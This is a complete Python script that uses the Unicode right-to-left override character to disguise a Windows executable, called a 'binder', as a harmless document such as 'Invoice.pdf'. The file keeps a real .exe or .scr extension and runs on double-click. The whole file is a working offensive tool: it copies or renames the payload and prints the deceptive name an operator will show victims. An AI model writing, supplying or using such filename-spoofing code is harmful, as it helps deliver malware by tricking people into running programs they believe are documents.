#!/usr/bin/env python3
"""rtlo_name.py — RTLO filename camouflage for the packaged binder.

U+202E (RIGHT-TO-LEFT OVERRIDE): everything after the marker renders
right-to-left, so

    Invoice<U+202E>fdp.exe   displays as:   Invoiceexe.pdf

The physical file always ends in .exe (Windows executes it on double-click);
the rendered name shows the document extension the operator chose.

Usage:
  python tools/rtlo_name.py --file binder.exe --name "Invoice.pdf"
"""

import argparse
import os
import shutil

RTL_OVERRIDE = "\u202e"


def camouflaged_name(display_name: str, real_ext: str) -> str:
    """File whose rendered form is display_name but whose real extension is
    real_ext ('.exe')."""
    base, _, fake = display_name.rpartition(".")
    if not base:
        raise SystemExit("--name needs a fake extension, e.g. Invoice.pdf")
    return base + RTL_OVERRIDE + fake[::-1] + real_ext


def rendered_form(filename: str) -> str:
    pre, _, post = filename.partition(RTL_OVERRIDE)
    return pre + post[::-1] if post else filename


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--file", help="packaged binder (.exe)")
    ap.add_argument("--name", required=True, help="display name incl. fake ext, e.g. Invoice.pdf")
    ap.add_argument("--move", action="store_true", help="rename instead of copy")
    ap.add_argument("--render-only", action="store_true", help="print the rendered name and exit")
    ap.add_argument("--real-ext", default="exe", choices=["exe", "scr"],
                        help="real executable extension (exe or scr)")
    ap.add_argument("--print-name", action="store_true",
                    help="print the physical (RTLO) name and exit")
    args = ap.parse_args()

    if args.render_only:
        print(rendered_form(camouflaged_name(args.name.strip(), "." + args.real_ext)))
        return
    if args.print_name:
        print(camouflaged_name(args.name.strip(), "." + args.real_ext))
        return

    if not args.file:
        raise SystemExit("--file is required to rename")
    src = os.path.abspath(args.file)
    ext = os.path.splitext(src)[1].lower()
    if ext not in (".scr", ".exe"):
        raise SystemExit("source must end in .exe (or .scr) to execute on double-click")

    real = "." + args.real_ext
    dst = os.path.join(os.path.dirname(src), camouflaged_name(args.name.strip(), real))
    (shutil.move if args.move else shutil.copy2)(src, dst)
    print(f"[+] wrote {dst}")
    print(f"    renders in Explorer as: {rendered_form(os.path.basename(dst))}")
    print(f"    real extension:         {real}")


if __name__ == "__main__":
    main()
